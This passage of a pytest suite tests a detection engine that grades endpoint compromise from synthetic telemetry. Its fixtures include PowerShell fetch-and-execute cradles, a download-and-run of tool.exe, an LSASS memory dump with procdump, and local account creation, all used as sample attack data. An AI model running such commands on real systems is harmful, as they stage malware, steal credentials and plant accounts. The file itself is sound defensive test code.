    assert s2.level == "attempted" and "destination" in s2.routes[0].reason


def test_s2_on_the_tied_content_hash_is_download_linked_and_edr_dependent():
    r = run(A.ROWS["9e"]())[3]
    d = r.downloads[0]
    assert r.compromise == "attempted" and "tied content hash" in r.paths[0].routes[0].reason and r.edr_dependent
    assert [h.tied for h in d.content_hashes] == [True] and d.state("content_hash_recorded") and d.state("file_created")


def test_ti_on_a_destination_matched_on_another_process_does_not_link():
    """CP-10 (b): the destination must be matched on PI-D's own flow."""
    s = A.row_15a()
    other = [A.proc("o", ts=A.t(50), pid=6500, parent=A.EXPLORER, user="CORP\\bob", cmd=A.enc("whoami")),
             A.net("on", A.t(52), "{o}", "198.51.100.70", pid=6500, port=80)]
    evs = [e for e in s.events if e.event_uid != "c:ti"] + other + [A.ti("ti", "198.51.100.70", "c:on", **A.MED)]
    res, c, a, r = run(A.Scenario(evs, s.proposals + [A.G("o", labels=["obfuscated_command"])]))
    ti_paths = [p for p in r.paths if "TI-U" in p.constituent_kinds and "U" in p.constituent_kinds]
    assert ti_paths and all(not any("TI-U" in rt.reason for rt in p.routes) for p in ti_paths)


# =========================================================================== download-linked M (COMP-DL, COMP-EXEC, COMP-PREC)
@pytest.mark.parametrize("row,level", [("9c", "attempted"), ("9m", "attempted"), ("9g", "probable"), ("9h", "confirmed"),
                                       ("15a", "attempted"), ("15b", "probable"), ("15c", "confirmed"), ("15e", "probable")])
def test_download_linked_levels(row, level):
    r = run(A.ROWS[row]())[3]
    assert r.compromise == level
    assert any(rt.route == "download_linked" and rt.level == level for p in r.paths for rt in p.routes if p.path_id in r.deciding_paths)


def test_9h_harmful_execution_is_the_s1_of_the_executed_content():
    r = run(A.ROWS["9h"]())[3]
    d = r.downloads[0]
    assert states(d)["harmful_execution_confirmed"] and [x.basis for x in d.executions] == ["script_argument"]
    assert d.harmful_indicators == [i for i in d.harmful_indicators if i.startswith("S1:")]


def test_15c_harmful_execution_is_a_corroborated_u_in_the_executed_tree():
    res, c, a, r = run(A.ROWS["15c"]())
    d = r.downloads[0]
    assert [x.basis for x in d.executions] == ["image"] and len(d.harmful_indicators) == 1
    hc = a.indicator(d.harmful_indicators[0])
    assert hc.kind == "U" and "local_account_creation" in hc.labels


def test_a_path_never_confirms_itself_by_its_own_constituent():
    """15c: on the path U(hc) + U(d), hc is a constituent, so that path is only probable; another path confirms."""
    res, c, a, r = run(A.ROWS["15c"]())
    hc = r.downloads[0].harmful_indicators[0]
    own = [p for p in r.paths if hc in p.constituents]
    assert own and all(p.level == "probable" for p in own) and r.compromise == "confirmed"


def test_15e_precedence_highest_level_over_paths():
    r = run(A.ROWS["15e"]())[3]
    assert sorted(p.level for p in r.paths) == ["attempted", "probable"] and r.compromise == "probable"


def test_9a_9f_activity_states_without_m_give_no_level():
    """COMP-R5 / TRI-R3: states are facts whatever the verdict; without M no compromise level applies."""
    r9a, r9f = run(A.ROWS["9a"]())[3], run(A.ROWS["9f"]())[3]
    assert r9a.compromise == r9f.compromise == "undetermined" and not r9a.paths and not r9f.paths
    assert states(r9a.downloads[0])["execution_instructed"] and not states(r9a.downloads[0])["execution_observed"]
    assert states(r9f.downloads[0])["execution_observed"] and not states(r9f.downloads[0])["harmful_execution_confirmed"]


def test_9l_unattributed_proxy_confirms_no_transfer_but_the_own_connection_is_an_attempt():
    d = run(A.ROWS["9l"]())[3].downloads[0]
    st = states(d)
    assert st["download_attempted"] and not st["transfer_confirmed"] and d.states["download_attempted"].record_uids == ["c:n"]


def test_transitions_need_attempt_evidence_cp12():
    """A download-linked path without download attempted / transfer confirmed gives no level, even with execution observed."""
    evs = [A.proc("d", pid=6100, parent=A.EXPLORER, user="CORP\\bob", cmd=A.DL_PLAIN), A.write("dw", A.t(4), "{d}", A.TOOL),
           A._exec_tool(), A.follow_on("uy")]
    res, c, a, r = run(A.Scenario(evs, [A.G("d", labels=["ingress_tool_transfer"]), A.G("uy", labels=["local_account_creation"])]))
    d = r.downloads[0]
    assert a.verdict_rule == "V1" and any(p.linked_downloads for p in r.paths)
    assert states(d)["execution_observed"] and not d.attempt_evidence
    assert r.compromise == "undetermined" and all(p.level is None for p in r.paths)


def test_p3_corroboration_probable_and_harmful_follow_on_in_the_child_tree_confirmed():
    assert run(A.ROWS["13b"]())[3].compromise == "probable"
    harm = A.proc("cd", ts=A.t(60), pid=7300, image=PROCDUMP, parent=A.PS, ppid=7120, user="CORP\\bob", cmd="procdump.exe -ma lsass.exe")
    s = A.row_13b()
    r = run(A.Scenario(s.events + [harm], s.proposals + [A.G("cd", labels=["credential_dumping"])]))[3]
    p3 = next(p for p in r.paths if "P3" in p.constituent_kinds)
    assert p3.level == "confirmed" and r.compromise == "confirmed"


def test_other_combinations_give_no_level():
    for row in ("4c", "7c"):
        r = run(A.ROWS[row]())[3]
        assert r.compromise == "undetermined" and {rt.route for p in r.paths for rt in p.routes} == {"other_combination"}


# =========================================================================== row 15d (revision 4.6) and its unapproved variant
def test_row_15d_rev4_6_unrelated_approved_download_never_upgrades():
    res, c, a, r = run(A.row_15d())
    assert r.compromise == "undetermined" and len(r.paths) == 1 and r.paths[0].linked_downloads == []
    d = r.downloads[0]
    assert d.process_key == "guid|adm05|{z}"
    st = states(d)
    assert st["download_attempted"] and st["transfer_confirmed"] and st["file_created"] and st["execution_observed"]
    assert not st["content_hash_recorded"] and not st["harmful_execution_confirmed"]
    covered = [rf for rf in a.red_flags if rf.root == d.root]
    assert sorted(rf.rf for rf in covered) == ["RF1", "RF4", "RF5"] and all(rf.covered for rf in covered)
    assert all(comp._linked(comp._View(res, c, a), rf, d) is None for rf in covered)       # covered: never "an uncovered RF"


def test_row_15d_unapproved_variant_is_download_linked_through_its_uncovered_rfs():
    res, c, a, r = run(A._row_15d_unapproved_variant())
    linked = [p for p in r.paths if p.linked_downloads]
    assert len(linked) == 6 and all(p.rule == "contributing_plus_rf" for p in linked)
    assert {k for p in linked for k in p.constituent_kinds} == {"U", "RF1", "RF4", "RF5"}
    assert r.compromise == "probable" and not states(r.downloads[0])["harmful_execution_confirmed"]
    uu = next(p for p in r.paths if p.rule == "two_independent_contributing")
    assert uu.level is None and uu.linked_downloads == []


# =========================================================================== activity states (F-7: none implies another)
def _dl(extra=(), cmd=A.DL_PLAIN, dst="198.51.100.70", flow_guid="{d}", flow_ts=2.0, proxy_ok=True, write_ok=True, uid="d", pid=6100):
    evs = [A.proc(uid, pid=pid, parent=A.EXPLORER, user="CORP\\bob", cmd=cmd),
           A.net(f"{uid}n", A.t(flow_ts), flow_guid, dst, pid=pid, port=80)]
    if proxy_ok:
        evs.append(A.proxy(f"{uid}px", A.t(flow_ts), dst, f"http://{dst}/tool.exe", port=80))
    if write_ok:
        evs.append(A.write(f"{uid}w", A.t(4), "{" + uid + "}", A.TOOL))
    return A.Scenario(evs + list(extra), [A.G(uid, labels=["ingress_tool_transfer"])])


def test_states_order_and_independence():
    d = run(_dl())[3].downloads[0]
    assert tuple(d.states) == STATES
    assert states(d) == {"download_requested": True, "download_attempted": True, "transfer_confirmed": True, "file_created": True,
                         "content_hash_recorded": False, "execution_instructed": False, "execution_observed": False,
                         "harmful_execution_confirmed": False}


def test_file_creation_never_confirms_transfer():
    st = states(run(_dl(proxy_ok=False))[3].downloads[0])
    assert st["file_created"] and st["download_attempted"] and not st["transfer_confirmed"]


def test_content_hash_never_confirms_transfer_and_is_untied_without_it():
    d = run(_dl(proxy_ok=False, extra=[A.sysmon29("h", A.t(5), "{d}", A.TOOL, A.sha("tool bytes"))]))[3].downloads[0]
    assert d.state("content_hash_recorded") and not d.state("transfer_confirmed")
    assert [(h.tied, h.tie_reason) for h in d.content_hashes] == [(False, "no independent transfer confirmation")]


def test_content_hash_is_tied_after_an_independent_transfer_confirmation():
    d = run(_dl(extra=[A.sysmon29("h", A.t(5), "{d}", A.TOOL, A.sha("tool bytes"))]))[3].downloads[0]
    assert [h.tied for h in d.content_hashes] == [True]


@pytest.mark.parametrize("kw,attempted", [(dict(flow_ts=61.0, proxy_ok=False), False),       # outside 60 s
                                          (dict(flow_ts=60.0, proxy_ok=False), True),        # boundary
                                          (dict(flow_guid="{other}", proxy_ok=False), False),  # another process's flow
                                          (dict(dst="198.51.100.99", proxy_ok=False), False)])  # not the URL host
def test_download_attempted_boundaries(kw, attempted):
    assert run(_dl(**kw))[3].downloads[0].state("download_attempted") is attempted


def test_proxy_for_another_url_confirms_nothing():
    evs = [A.proc("d", pid=6100, parent=A.EXPLORER, user="CORP\\bob", cmd=A.DL_PLAIN),
           A.net("dn", A.t(2), "{d}", "198.51.100.70", pid=6100, port=80),
           A.proxy("dpx", A.t(2), "198.51.100.70", "http://198.51.100.70/other.exe", port=80)]
    d = run(A.Scenario(evs, [A.G("d", labels=["ingress_tool_transfer"])]))[3].downloads[0]
    assert d.state("download_attempted") and d.states["download_attempted"].record_uids == ["c:dn"]
    assert not d.state("transfer_confirmed")


def test_hostname_urls_are_never_resolved():
    cmd = A.DL_PLAIN.replace("http://198.51.100.70/tool.exe", A.HOST_URL)
    evs = [A.proc("d", pid=6100, parent=A.EXPLORER, user="CORP\\bob", cmd=cmd), A.net("dn", A.t(2), "{d}", "198.51.100.70", pid=6100, port=80)]
    r = run(A.Scenario(evs, [A.G("d", labels=["ingress_tool_transfer"])]))[3]
    d = r.downloads[0]
    assert d.destinations == [] and d.unresolved_hosts == ["cdn.example.net"] and not d.state("download_attempted")
    assert any(lm.kind == "destination_hostname_unresolved" for lm in r.limitations)
    evs.append(A.proxy("dpx", A.t(2), "198.51.100.70", A.HOST_URL, port=80))
    d2 = run(A.Scenario(evs, [A.G("d", labels=["ingress_tool_transfer"])]))[3].downloads[0]
    assert d2.state("download_attempted") and d2.state("transfer_confirmed")              # the named URL's proxy record


def test_stager_own_start_is_never_execution_observed_r5():
    d = run(A.ROWS["9a"]())[3].downloads[0]
    assert d.state("execution_instructed") and not d.state("execution_observed") and not d.executions


def test_stager_naming_its_own_output_as_a_call_target_is_still_not_execution_observed_r5():
    """Even with its write recorded at its own start instant and the path as its -Command call target, PI-D never counts."""
    cmd = r"powershell.exe -Command & 'C:\Users\Public\tool.exe'; Invoke-WebRequest -Uri http://198.51.100.70/tool.exe -OutFile C:\Users\Public\tool.exe"
    evs = [A.proc("d", pid=6100, parent=A.EXPLORER, user="CORP\\bob", cmd=cmd), A.write("dw", A.t(0), "{d}", A.TOOL)]
    d = run(A.Scenario(evs, [A.G("d", labels=["ingress_tool_transfer"])]))[3].downloads[0]
    assert d.state("file_created") and script_arguments(cmd)[0] == A.TOOL and not d.state("execution_observed")


@pytest.mark.parametrize("cmd,instructed", [
    ("powershell.exe -Command iex (New-Object Net.WebClient).DownloadString('http://198.51.100.70/s.ps1')", True),
    ("powershell.exe -Command iex $env:X; (New-Object Net.WebClient).DownloadFile('http://198.51.100.70/s.ps1','C:\\x\\s.ps1')", False),
])
def test_in_memory_instruction_needs_an_invoked_downloaded_string(cmd, instructed):
    assert run(_dl(cmd=cmd, proxy_ok=False, write_ok=False))[3].downloads[0].state("execution_instructed") is instructed


def test_file_created_needs_a_sysmon_11_record_of_a_path_named_by_the_command():
    """CP-5: an EDR file record alone, or a Sysmon 11 record of a path the command does not name, is not *file created*."""
    edr = A.edr_file("ef", A.t(4), "{d}", A.TOOL, A.sha("tool bytes"))
    d1 = run(_dl(write_ok=False, extra=[edr]))[3].downloads[0]
    assert not d1.state("file_created") and d1.content_paths == [] and d1.state("content_hash_recorded")
    d2 = run(_dl(write_ok=False, extra=[A.write("ow", A.t(4), "{d}", r"C:\Users\Public\other.exe")]))[3].downloads[0]
    assert not d2.state("file_created") and d2.content_paths == []


def test_a_follow_on_with_evidence_before_the_execution_is_not_subsequent():
    """CP-9: one support group spanning an earlier process and the executed tree is not a *subsequent* indicator."""
    s = A.row_15c()
    pre = A.proc("pre", ts=A.t(10), pid=5900, image=NET, parent=A.EXPLORER, ppid=1, user="CORP\\carol", cmd="net.exe user tmp2 P@ss /add")
    props = [p for p in s.proposals if p.group_id != "G:hc"] + [A.G("pre", "hc", labels=["local_account_creation"])]
    res, c, a, r = run(A.Scenario(s.events + [pre], props))
    grp = next(i for i in a.indicators if i.group_id == "G:pre+hc")
    assert grp.indicator_id in comp._View(res, c, a).corroborated_u
    assert r.downloads[0].harmful_indicators == [] and r.compromise == "probable"


def test_an_explained_indicator_is_never_a_harmful_follow_on():
    """CP-9 guard, on a copy of 9h's AGG result where the executed content's S1 is marked explained."""
    res, c, a = A.row_9h().run()
    s1 = next(i for i in a.indicators if i.kind == "S1")
    inds = [i.model_copy(update={"explained": True}) if i.indicator_id == s1.indicator_id else i for i in a.indicators]
    r = analyze_compromise(res, c, a.model_copy(update={"indicators": inds}))
    assert r.downloads[0].harmful_indicators == [] and r.compromise == "probable"


def test_in_memory_execution_is_instructed_but_not_observable():
    cmd = "powershell.exe -Command iex (New-Object Net.WebClient).DownloadString('http://198.51.100.70/s.ps1')"
    r = run(_dl(cmd=cmd, proxy_ok=False, write_ok=False))[3]
    d = r.downloads[0]
    assert d.state("execution_instructed") and not d.state("execution_observed")
    assert {"content_path_unknown", "execution_not_observable"} <= {lm.kind for lm in r.limitations}


def test_execute_indicator_without_reference_to_the_content_is_not_instruction():
    cmd = A.DL_PLAIN + r"; Start-Process notepad.exe"
    d = run(_dl(cmd=cmd))[3].downloads[0]
    assert not d.state("execution_instructed") and "not established" in d.states["execution_instructed"].reason


@pytest.mark.parametrize("image,cmd,observed", [
    (A.TOOL, A.TOOL, True),                                                                    # image is the path
    (A.PS, r"powershell.exe -ExecutionPolicy Bypass -File C:\Users\Public\tool.exe", True),    # -File argument
    (A.CMD, r"cmd.exe /c C:\Users\Public\tool.exe", True),                                     # /c argument
    (A.PS, "powershell.exe -Command \"& 'C:\\Users\\Public\\tool.exe'\"", True),               # -Command call target
    (A.PS, A.enc(r"& 'C:\Users\Public\tool.exe'"), True),                                      # fully decoded call target
    (A.CMD, r"cmd.exe /c type C:\Users\Public\tool.exe", False),                               # reads, does not run
    (r"C:\Windows\System32\notepad.exe", r"notepad.exe C:\Users\Public\tool.exe", False),      # not an interpreter
    (A.PS, r"powershell.exe -File C:\Users\Public\tool.exe.bak", False),                       # another path
])
def test_execution_observed_needs_the_image_or_the_script_argument(image, cmd, observed):
    x = A.proc("x", ts=A.t(30), pid=6200, image=image, parent=A.EXPLORER, ppid=1, user="CORP\\bob", cmd=cmd)
    assert run(_dl(extra=[x]))[3].downloads[0].state("execution_observed") is observed


@pytest.mark.parametrize("kw", [dict(ts=3.0), dict(host="adm06")])
def test_execution_before_the_write_or_on_another_host_is_not_observed(kw):
    x = A.proc("x", ts=A.t(kw.get("ts", 30.0)), pid=6200, image=A.TOOL, parent=A.EXPLORER, ppid=1, user="CORP\\bob", cmd=A.TOOL,
               host=kw.get("host", "adm05"))
    assert not run(_dl(extra=[x]))[3].downloads[0].state("execution_observed")


def test_an_intervening_write_by_another_process_makes_execution_unattributable():
    """Two downloads write the same path; the later execution belongs to the later writer only."""
    s = A.row_15b()
    d2 = A._download("d2", pid=6400, dst="198.51.100.71", ts=200)
    x2 = A.proc("x2", ts=A.t(230), pid=6600, image=A.TOOL, parent=A.EXPLORER, ppid=1, user="CORP\\bob", cmd=A.TOOL)
    r = run(A.Scenario(s.events + d2 + [x2], s.proposals))[3]
    first, second = r.download("guid|adm05|{d}"), r.download("guid|adm05|{d2}")
    assert [x.process_key for x in first.executions] == ["guid|adm05|{te}"]
    assert [x.process_key for x in second.executions] == ["guid|adm05|{x2}"]
    assert any(lm.kind == "execution_not_attributable" for lm in r.limitations) and r.compromise == "probable"


def _second_plain_download():
    return [A.proc("e", ts=A.t(200), pid=6400, parent=A.EXPLORER, user="CORP\\bob",
                   cmd=A.DL_PLAIN.replace("198.51.100.70", "198.51.100.71").replace("tool.exe", "tool2.exe")),
            A.net("en", A.t(202), "{e}", "198.51.100.71", pid=6400, port=80),
            A.proxy("epx", A.t(202), "198.51.100.71", "http://198.51.100.71/tool2.exe", port=80),
            A.write("ew", A.t(204), "{e}", r"C:\Users\Public\tool2.exe"),
            A.proc("ex", ts=A.t(230), pid=6600, image=r"C:\Users\Public\tool2.exe", parent=A.PS, ppid=6400, user="CORP\\bob",
                   cmd=r"C:\Users\Public\tool2.exe")]


def test_an_unlinked_download_never_changes_the_level():
    """15a + the revision-4.6 approved ConfigMgr download (covered RF1/RF4/RF5), whose content is executed: no M constituent
    is on it, so it never changes the level. Its write of the same path also makes a later run unattributable to D."""
    s = A.row_15a()
    r = run(A.Scenario(s.events + A._approved_configmgr_download() + [A._payload_exec_15d()], s.proposals))[3]
    z = r.download("guid|adm05|{z}")
    assert z.state("execution_observed") and r.compromise == "attempted"
    assert all("guid|adm05|{z}" not in p.linked_downloads for p in r.paths)
    assert not r.download("guid|adm05|{d}").executions and any(lm.kind == "execution_not_attributable" for lm in r.limitations)


def test_a_second_plain_download_is_linked_by_its_own_uncovered_red_flags():
    """Literal §5.8(a) (OC-1 decision): an uncovered RF on PI-D's root that forms an M path links the download."""
    s = A.row_15a()
    r = run(A.Scenario(s.events + _second_plain_download(), s.proposals))[3]
    linked = [p for p in r.paths if "guid|adm05|{e}" in p.linked_downloads]
    assert linked and all(p.rule == "contributing_plus_rf" for p in linked) and r.compromise == "probable"


def test_a_shared_support_group_is_one_indicator_and_links_once():
    s = A.row_15a()
    res, c, a, r = run(A.Scenario(s.events, [A.G("d", "dn", "dpx", labels=["ingress_tool_transfer"])]))
    assert r.compromise == "attempted" and all(p.linked_downloads == ["guid|adm05|{d}"] for p in r.paths if p.level)


# =========================================================================== boundary obligations and no-upgrade guarantees
def test_g1_linkage_uses_the_authoritative_roots_not_the_display_root():
    res, c, a = A.row_15a().run()
    v = comp._View(res, c, a)
    d = analyze_compromise(res, c, a).downloads[0]
    base = dict(kind="U", tier="U", evidence_provenance="local", observables=["x"], record_uids=[])
    assert comp._linked(v, Indicator(indicator_id="U:x", root="PI:other", roots=["PI:other", d.root], **base), d)
    assert comp._linked(v, Indicator(indicator_id="U:y", root=d.root, roots=["PI:other"], **base), d) is None


def test_g2_g5_g8_diagnostics_pairs_and_legacy_fields_are_never_consumed():
    res, c, a = A.row_15c().run()
    ref = analyze_compromise(res, c, a).model_dump_json()
    m = a.m.model_copy(deep=True)
    m.v2_rejected_candidate = V2RejectedCandidate(rule="unexplained_S", constituents=["S1:fake"], excluded=["S1:fake: test"])
    m.pairs = m.pairs + [PairDecision(a="U:fake", b="U:fake2", status="unresolved", independent=False, rule="I-1", reason="test")]
    m.constituents, m.rule = ["U:fake"], "unexplained_S"
    assert analyze_compromise(res, c, a.model_copy(update={"m": m})).model_dump_json() == ref


@pytest.mark.parametrize("rule,verdict,expected", [("V4", "insufficient_evidence", "undetermined"), ("V2", "conflicting", "undetermined"),
                                                   ("V3", "benign", "none_observed")])
def test_compromise_follows_the_verdict_and_never_upgrades_it(rule, verdict, expected):
    res, c, a = A.row_15c().run()
    r = analyze_compromise(res, c, a.model_copy(update={"verdict": verdict, "verdict_rule": rule}))
    assert r.compromise == expected and r.verdict == verdict and r.paths == []


@pytest.mark.parametrize("row", sorted(COMP_ROWS))
def test_comp_never_mutates_its_inputs_and_is_reproducible(row):
    res, c, a = COMP_ROWS[row]().run()
    before = (res.model_dump_json(), c.model_dump_json(), a.model_dump_json())
    r1 = analyze_compromise(res, c, a).model_dump_json()
    assert (res.model_dump_json(), c.model_dump_json(), a.model_dump_json()) == before
    assert analyze_compromise(res, c, a).model_dump_json() == r1


@pytest.mark.parametrize("row", ["9h", "15c", "15e", "1d", "3b", "13b", "9e"])
def test_outputs_are_invariant_under_input_permutation(row):
    s = COMP_ROWS[row]()
    ref = run(s)[3].model_dump_json()
    for seed in (1, 2):
        evs = list(s.events)
        random.Random(seed).shuffle(evs)
        assert run(A.Scenario(evs, list(reversed(s.proposals)), s.signature))[3].model_dump_json() == ref


def test_every_path_level_is_justified_by_a_route():
    for row, fn in sorted(COMP_ROWS.items()):
        r = run(fn())[3]
        for p in r.paths:
            assert p.routes and p.level == max((rt.level for rt in p.routes if rt.level), key=comp.LEVEL_RANK.__getitem__, default=None)
        assert (r.compromise in ("none_observed", "undetermined")) == (not r.deciding_paths), row


# =========================================================================== script-argument parser (CP-8)
@pytest.mark.parametrize("cmd,expected", [
    (r"powershell.exe -File C:\a.ps1", [r"C:\a.ps1"]),
    (r'cscript.exe "C:\a b.vbs"', [r"C:\a b.vbs"]),
    (r"cmd.exe /c C:\a.exe /quiet", [r"C:\a.exe"]),
    ("powershell.exe -Command \"& 'C:\\a.ps1'\"", [r"C:\a.ps1"]),
    (r"powershell.exe -Command . C:\a.ps1", [r"C:\a.ps1"]),
    (r"powershell.exe -NoProfile", []),
    ("", []),
])
def test_script_arguments(cmd, expected):
    assert script_arguments(cmd) == expected


def test_timing_uses_utc_instants():
    """Execution at the same instant written with another offset is still at/after the write."""
    from datetime import timezone
    x_ts = A.t(30).astimezone(timezone(timedelta(hours=5)))
    x = A.proc("x", ts=x_ts, pid=6200, image=A.TOOL, parent=A.EXPLORER, ppid=1, user="CORP\\bob", cmd=A.TOOL)
    assert run(_dl(extra=[x]))[3].downloads[0].state("execution_observed")
